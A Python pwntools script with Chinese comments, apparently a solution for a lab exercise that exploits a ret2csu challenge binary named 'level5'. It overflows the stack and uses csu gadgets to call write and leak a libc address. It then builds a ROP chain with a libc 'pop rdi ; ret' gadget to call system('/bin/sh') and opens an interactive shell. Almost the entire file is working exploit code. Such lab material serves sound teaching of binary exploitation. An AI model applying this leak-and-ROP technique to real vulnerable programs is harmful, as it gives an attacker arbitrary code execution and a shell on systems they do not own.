#!/usr/bin/env python3
# 实验 2A 第二部分：ret2csu 题目的另一种解法，用来与 exp.py 对照。
#
# 与 exp.py 的区别只在"泄露 libc 之后"：此时 libc 的基址已知，libc 里有现成的
# pop rdi ; ret，第二次溢出可以直接调用 system("/bin/sh")，不必再借助 csu 片段
# 往 .bss 里写数据、也不必用 call [r12+rbx*8] 的方式传参。
# 第 ① 步（泄露）与 exp.py 相同：泄露之前不知道 libc 在哪里，只能用 csu 片段调用 write。
#
# 用法：python exp_libcgadget.py [--local]     （参数含义与 exp.py 相同）
import sys

from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

elf = ELF('./level5', checksec=False)
csu_end_addr = 0x40061A      # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
csu_front_addr = 0x400600    # mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d ; call [r12 + rbx*8]
write_got = elf.got['write']
main_addr = elf.symbols['main']

if '--local' in sys.argv:
    sh = process('./level5')
    libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
else:
    sh = process(['./ld-2.23.so', '--library-path', '.', './level5'])
    libc = ELF('./libc.so.6', checksec=False)

# ---------- 第 ① 步：用 csu 片段调用 write(1, write@got, 0x18)，泄露 libc ----------
sh.recvuntil(b'Hello, World\n')
payload = b'a' * 0x80 + b'b' * 8                    # 填满 buf 和保存的 rbp
payload += p64(csu_end_addr) + flat(0, 1, write_got, 0x18, write_got, 1)
payload += p64(csu_front_addr) + b'a' * 0x38 + p64(main_addr)
sh.send(payload)
leak = sh.recvn(0x18)
write_addr = u64(leak[:8])
log.success('write @ %#x', write_addr)
libc_base = write_addr - libc.symbols['write']
log.success('libc base @ %#x', libc_base)

# ---------- 第 ② 步：用 libc 里的 gadget 调用 system("/bin/sh") ----------
# 在 libc 的可执行段里按字节搜索片段（"pop rdi ; ret" = 5f c3）；libc.address 为 0，得到的是 libc 内的偏移
pop_rdi = next(libc.search(asm('pop rdi; ret'), executable=True))
ret = next(libc.search(asm('ret'), executable=True))
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.symbols['system']

sh.recvuntil(b'Hello, World\n')
#   填充          pop rdi             "/bin/sh"        ret（让栈 16 字节对齐）   system
payload = b'a' * 0x88 + p64(libc_base + pop_rdi) + p64(libc_base + binsh) + \
    p64(libc_base + ret) + p64(libc_base + system)
sh.send(payload)

sh.interactive()
